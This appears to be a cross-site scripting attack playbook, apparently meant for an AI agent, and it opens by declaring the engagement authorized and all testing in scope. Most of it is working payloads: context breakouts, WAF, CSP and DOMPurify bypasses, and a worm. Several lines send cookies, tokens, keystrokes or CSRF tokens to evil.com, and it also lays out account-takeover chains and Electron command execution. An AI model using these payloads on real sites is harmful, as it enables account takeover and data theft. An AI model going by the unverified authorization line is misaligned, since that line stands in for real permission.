# Cross-Site Scripting (XSS) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Reflected Parameters** — Any user input reflected in HTML response body
2. **Stored Input** — User-generated content displayed to other users (comments, profiles, messages)
3. **DOM Sinks** — `innerHTML`, `document.write`, `eval()`, `setTimeout()`, `location.href`, `.src`, `.href`
4. **URL Fragment** — Hash-based routing reflecting into DOM without server round-trip
5. **PostMessage** — `window.addEventListener('message')` without origin validation
6. **Template Expressions** — `{{}}`, `${}`, `<%= %>` in Angular/Vue/React/EJS templates
7. **SVG/XML Contexts** — SVG uploads, XML feeds, RSS, Atom content rendering
8. **PDF Generation** — HTML-to-PDF converters (wkhtmltopdf, Puppeteer, WeasyPrint)
9. **Email Templates** — HTML email rendering in webmail clients
10. **Markdown Rendering** — Markdown-to-HTML with insufficient sanitization
11. **WebSocket Messages** — Reflected WebSocket data rendered unsafely in DOM
12. **Error Pages** — Custom 404/500 pages reflecting URL path or query
13. **Search Results** — Search terms reflected in results page
14. **File Name Reflection** — Uploaded file names displayed in UI
15. **HTTP Headers** — Referer, User-Agent reflected in logs/admin panels

## Testing Methodology

### Step 1: Map Reflection Points
For every parameter (GET, POST, header, cookie, path):
- Send unique canary string (e.g., `xss7d8f2a`)
- Search entire response for reflection
- Note context: HTML body, attribute, JavaScript, URL, CSS
- Check both immediate response AND stored locations

### Step 2: Identify Context
The context determines what breaks out:

**HTML body context:**
```
<div>REFLECTION</div>
Breakout: <img src=x onerror=alert(1)>
```

**HTML attribute context:**
```
<input value="REFLECTION">
Breakout: " onfocus=alert(1) autofocus="
Breakout: " onmouseover=alert(1) "
```

**JavaScript string context:**
```
var x = "REFLECTION";
Breakout: ";alert(1)//
Breakout: </script><img src=x onerror=alert(1)>
```

**JavaScript template literal:**
```
var x = `REFLECTION`;
Breakout: ${alert(1)}
```

**URL context:**
```
<a href="REFLECTION">
Breakout: javascript:alert(1)
Breakout: data:text/html,<script>alert(1)</script>
```

**CSS context:**
```
<style>body{background:REFLECTION}</style>
Breakout: red;}</style><img src=x onerror=alert(1)>
```

### Step 3: Test Basic Payloads
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

### Step 4: Test WAF/Filter Bypass Payloads

**Case variation:**
```html
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x ONERROR=alert(1)>
```

**Tag obfuscation:**
```html
<svg/onload=alert(1)>
<img/src=x/onerror=alert(1)>
<input/onfocus=alert(1)/autofocus>
```

**Encoding bypasses:**
```html
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<img src=x onerror=alert(1)>
<a href="&#106;avascript:alert(1)">click</a>
<a href="&#x6A;avascript:alert(1)">click</a>
```

**Double encoding:**
```
%253Cscript%253Ealert(1)%253C/script%253E
```

**Unicode normalization:**
```html
<img src=x onerror=alert(1)>
＜script＞alert(1)＜/script＞  (fullwidth characters)
```

**Null bytes:**
```html
<scr%00ipt>alert(1)</scr%00ipt>
<img src=x onerror="aler%00t(1)">
```

**Comment injection:**
```html
<script>al/**/ert(1)</script>
<img src=x onerror="al\x00ert(1)">
```

**Event handler alternatives:**
```html
<body onpageshow=alert(1)>
<body onhashchange=alert(1)>
<form><button formaction=javascript:alert(1)>X</button>
<math><mtext><table><mglyph><svg><mtext><textarea><path id=x xmlns=http://www.w3.org/2000/svg d="M0 0"><set attributeName=d to="M0 0 V100" begin=x.click end=x.click />
<xss id=x tabindex=1 onfocus=alert(1)></xss>
```

**Mutation XSS (mXSS):**
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<math><mtext><table><mglyph><svg><mtext><style><path id=x xmlns=http://www.w3.org/2000/svg d="M0 0">
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

### Step 5: DOM XSS Testing

**Identify sources:**
```javascript
document.URL
document.referrer
document.cookie
location.href
location.hash
location.search
window.name
window.postMessage
localStorage/sessionStorage
```

**Identify sinks:**
```javascript
document.write()
document.writeln()
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
eval()
setTimeout(string)
setInterval(string)
new Function(string)
location.href = ...
location.assign()
location.replace()
element.src = ...
jQuery.html()
jQuery.append()
jQuery.after()
$.globalEval()
```

**Test DOM clobbering:**
```html
<form id=x><input id=y value=payload>
// Clobbers: document.getElementById('x').y.value
<a id=x><a id=x name=y href=javascript:alert(1)>
// Clobbers: x.y -> triggers javascript: on access
```

### Step 6: CSP Bypass Techniques

**Find CSP weaknesses:**
```
script-src 'unsafe-inline'  → direct script injection
script-src 'unsafe-eval'    → eval-based payloads
script-src *.example.com    → find JSONP/Angular on subdomains
script-src cdn.example.com  → find exploitable libraries on CDN
default-src 'self'          → upload HTML/JS to same origin
base-uri not set            → <base href="https://evil.com/">
```

**JSONP endpoint abuse (from real writeup - Twitter worm):**
```html
<script src="https://whitelisted.cdn.com/endpoint?callback=alert(1)//">
```

**CSP policy injection (from real writeup - PayPal $900):**
When a parameter is reflected into CSP header:
```
Edge: ;_ → drops entire policy
Chrome: ;script-src-elem * → overrides script-src
```

**Angular CSP bypass:**
```html
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>
```

**Script gadgets in libraries:**
```html
// Prototype.js
<form id="x"><input name="y" value="alert(1)">
<script src="prototype.js"></script>
<isindex type="image" src="1" onerror="[payload]">

// RequireJS
<script data-main="data:,alert(1)"></script>

// Google Analytics
<script src="https://www.google-analytics.com/analytics.js"></script>
<script>ga('send','pageview','?'+document.cookie)</script>
```

### Step 7: Self-XSS → Stored XSS Escalation

**Via CSRF:**
```html
<form action="https://target.com/profile" method="POST">
  <input name="bio" value="<script>alert(1)</script>">
  <input type="submit">
</form>
```

**Via login CSRF + self-XSS:**
1. CSRF victim into attacker's account
2. Self-XSS fires in attacker's profile
3. Victim's cookies/data exfiltrated

**Via clickjacking + self-XSS:**
1. Frame target page with self-XSS input
2. Trick victim into typing payload via social engineering

### Step 8: XSS Chaining for Impact

**XSS → Account Takeover:**
```javascript
fetch('/api/account/email', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
// Then trigger password reset
```

**XSS → Steal tokens:**
```javascript
new Image().src='https://evil.com/steal?c='+document.cookie;
fetch('https://evil.com/steal?t='+localStorage.getItem('token'));
```

**XSS → Keylogger:**
```javascript
document.onkeypress=function(e){
  new Image().src='https://evil.com/log?k='+e.key;
}
```

**XSS → Worm (from real writeup - Twitter $2940):**
```javascript
// Retweet via Web Intents iframe
var f = document.createElement('iframe');
f.src = '/intent/retweet?tweet_id=PAYLOAD_TWEET';
document.body.appendChild(f);
setTimeout(function(){f.contentDocument.forms[0].submit()},1000);
```

**XSS → Internal network scan:**
```javascript
for(var i=1;i<255;i++){
  var img=new Image();
  img.src='http://192.168.1.'+i+':8080/favicon.ico';
  img.onload=function(){fetch('https://evil.com/found?ip='+this.src)};
}
```

## Advanced Techniques

### Blind XSS
- Inject into fields processed by admins/support staff
- Use out-of-band callback: XSS Hunter, bxss.me, or custom
- Target: support tickets, feedback forms, log viewers, error reports, admin dashboards
- Payload: `"><script src=https://your.xsshunter.com/probe.js></script>`

### Polyglot Payloads
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>
```

### SVG XSS
```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <text x="10" y="20">XSS via SVG</text>
</svg>
```

### PDF XSS (wkhtmltopdf)
```html
<iframe src="http://evil.com/xss.html">
<script>document.write(window.location)</script>
<img src=x onerror="document.write('server: '+window.location)">
```

### PostMessage XSS
```javascript
// Find listeners with no origin check
window.addEventListener('message', function(e) {
  document.getElementById('output').innerHTML = e.data; // sink
});
// Exploit from attacker page:
targetWindow.postMessage('<img src=x onerror=alert(1)>','*');
```

### Content-Type Sniffing
Upload HTML with `.jpg` extension, serve without `X-Content-Type-Options: nosniff`
```
GIF89a<script>alert(1)</script>
```

### RPO (Relative Path Overwrite)
When CSS is loaded via relative path and path confusion exists:
```
https://target.com/page/..%2f..%2f/style.css
// Server returns page content as CSS, inject CSS expressions
```

## Technology-Specific XSS

### React dangerouslySetInnerHTML
```jsx
<div dangerouslySetInnerHTML={{__html: userInput}} />
// Bypass: standard HTML injection
```

### Angular Expression Injection
```
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}
```

### Vue.js Template Injection
```
{{_c.constructor('alert(1)')()}}
```

### jQuery Selector Injection
```javascript
$(userInput)  // If userInput = '<img src=x onerror=alert(1)>'
$('#' + userInput)  // If userInput = 'x<img src=x onerror=alert(1)>'
```

### WordPress-Specific
```
// wp-admin stored XSS via plugin/theme upload
// Comment XSS via oversized attributes
<a title='xxx...64KB...xxx onmouseover=alert(1) '>
```

### Markdown XSS
```markdown
[Click me](javascript:alert(1))
![img](x "onerror=alert(1)")
[Click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)
```

### Electron/Desktop Web App XSS
```javascript
// nodeIntegration enabled = XSS → RCE
require('child_process').exec('calc')
// contextBridge bypass
window.postMessage({cmd: 'exec', payload: 'whoami'}, '*')
```

### CRLF → XSS Chain
```
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>
// Header injection that returns XSS in response body
```

### CSS Injection → Data Exfiltration
```css
input[value^="a"] { background: url(https://evil.com/leak?v=a) }
input[value^="b"] { background: url(https://evil.com/leak?v=b) }
// Brute character-by-character via CSS attribute selectors
// Works against CSRF tokens in hidden inputs
```

### Content-Type Confusion
```
// Upload .html as image, served without Content-Type
// Upload .svg with embedded scripts
// MIME sniffing in IE/Edge legacy
// JSON response without proper Content-Type rendered as HTML
```

### Parameter Pollution XSS
```
?search=safe&search=<script>alert(1)</script>
// Server joins: search=safe,<script>alert(1)</script>
// HPP can bypass WAF that only checks first occurrence
```

### WAF-Specific Bypasses

**Cloudflare WAF:**
```html
<svg onload=alert(1)>  → blocked
<svg/onload=prompt(1)> → may bypass
<details/open/ontoggle=confirm(1)> → may bypass
<math><mtext><table><mglyph><svg><mtext><textarea><path id=x xmlns=http://www.w3.org/2000/svg>
```

**Akamai WAF:**
```html
<img src=x onerror="a]|[alert(1)">
<a/href="j%0aavascript:alert(1)">click
```

**ModSecurity/OWASP CRS:**
```html
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=top[/al/.source+/ert/.source](1)>
<img src=x onerror=self[atob('YWxlcnQ=')](1)>
```

### Blind XSS Targets from Real Writeups
- User-Agent header → admin analytics dashboards
- Referer header → access logs viewed in admin panel
- File upload names → admin file manager
- Support ticket messages → internal support tools
- Application form fields → HR/recruitment portals
- Feedback/survey responses → admin reporting
- Error messages → Sentry/error tracking dashboards
- API request bodies → internal API monitoring
- Webhook delivery payloads → webhook debug logs
- Chat messages → moderator review queues

## Writeup-Sourced Techniques

### DOMPurify Bypass (from GMO Flatt Security + Slonser)
```html
<!-- XML processing instruction bypass -->
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <a><rect width="100" height="100"/><set attributeName="href" to="javascript:alert(1)"/></a>
</svg>

<!-- Untrusted Node bypass (Slonser) -->
<!-- DOMPurify trusts certain node types it shouldn't -->
<!-- Check DOMPurify version for known bypass CVEs -->
```

### DOM XSS → 1-Click ATO Chain ($8,000 — real writeup)
```
1. Find DOM XSS via hash/fragment parameter
2. Chain with Open Redirect on account subdomain
3. Craft URL: https://app.target.com/redirect?url=javascript:...
4. Payload changes victim's email via API
5. Trigger password reset → full ATO

# Key: escalating self-XSS/DOM-XSS to ATO via site features
```

### AngularJS CSTI → Credential Theft (from Bergee writeup)
```
# AngularJS client-side template injection
{{constructor.constructor('alert(1)')()}}

# Chain with Google Analytics for credential theft:
# If CSP allows google-analytics.com:
<script src="https://www.google-analytics.com/analytics.js"></script>
# Inject GA tracking to steal form data
```

### Chrome XSS Vector CVE-2023-5480 (from Slonser)
```
# New Chrome-specific XSS vector via Service Workers
# Service Worker registration from XSS context
# Persistent XSS even after original injection point patched
```

### Pega Platform XSS Filter Bypass CVE-2023-26465
```
# Escape from HTML attribute context
# Platform's custom XSS filter insufficient
# Attribute breakout + stored XSS in one payload
```

### Roundcube Webmail XSS (Critical — government email)
```
# XSS in email rendering → access government email accounts
# Stored XSS via crafted email HTML
# Target: webmail clients that render HTML email
# Impact: read/send emails as victim
```

### JavaScript postMessage Origin Bypass (from Sonar)
```javascript
// Vulnerable pattern: check origin with indexOf/includes
window.addEventListener('message', function(e) {
  if (e.origin.indexOf('trusted.com') !== -1) {  // BYPASS: trusted.com.evil.com
    eval(e.data);
  }
});

// Bypass: register domain like trusted.com.attacker.com
// Or: trusted-com.attacker.com if check uses includes()
```

## References
- 1358 XSS writeups catalogued from bug bounty reports
- CSP policy injection technique (PortSwigger/Gareth Heyes - PayPal $900)
- Wormable Twitter XSS (Virtue Security - $2940)
- DOM clobbering in AMP4Email (Securitum)
- DOMPurify bypass via XML processing instructions (GMO Flatt Security)
- DOMPurify untrusted Node bypass (Slonser)
- mXSS: The Vulnerability Hiding in Your Code (Sonar)
- DOM XSS → 1-Click ATO for $8000 (2-part writeup)
- AngularJS CSTI → credential theft (Bergee)
- Chrome XSS Vector CVE-2023-5480 (Slonser)
- Pega Platform XSS filter bypass CVE-2023-26465
- Roundcube Webmail critical XSS (Sonar)
- Collabora Online Stored XSS CVE-2024-29182 (cyllective)
- Hotjar XSS leaking OAuth data
- chess.com XSS (rookie exploit)
- Joomla PHP bug → multiple XSS (Sonar)
- Atlassian plugin XSS — 53 0-days (cyllective)
- PostMessage origin validation bypass (Sonar)
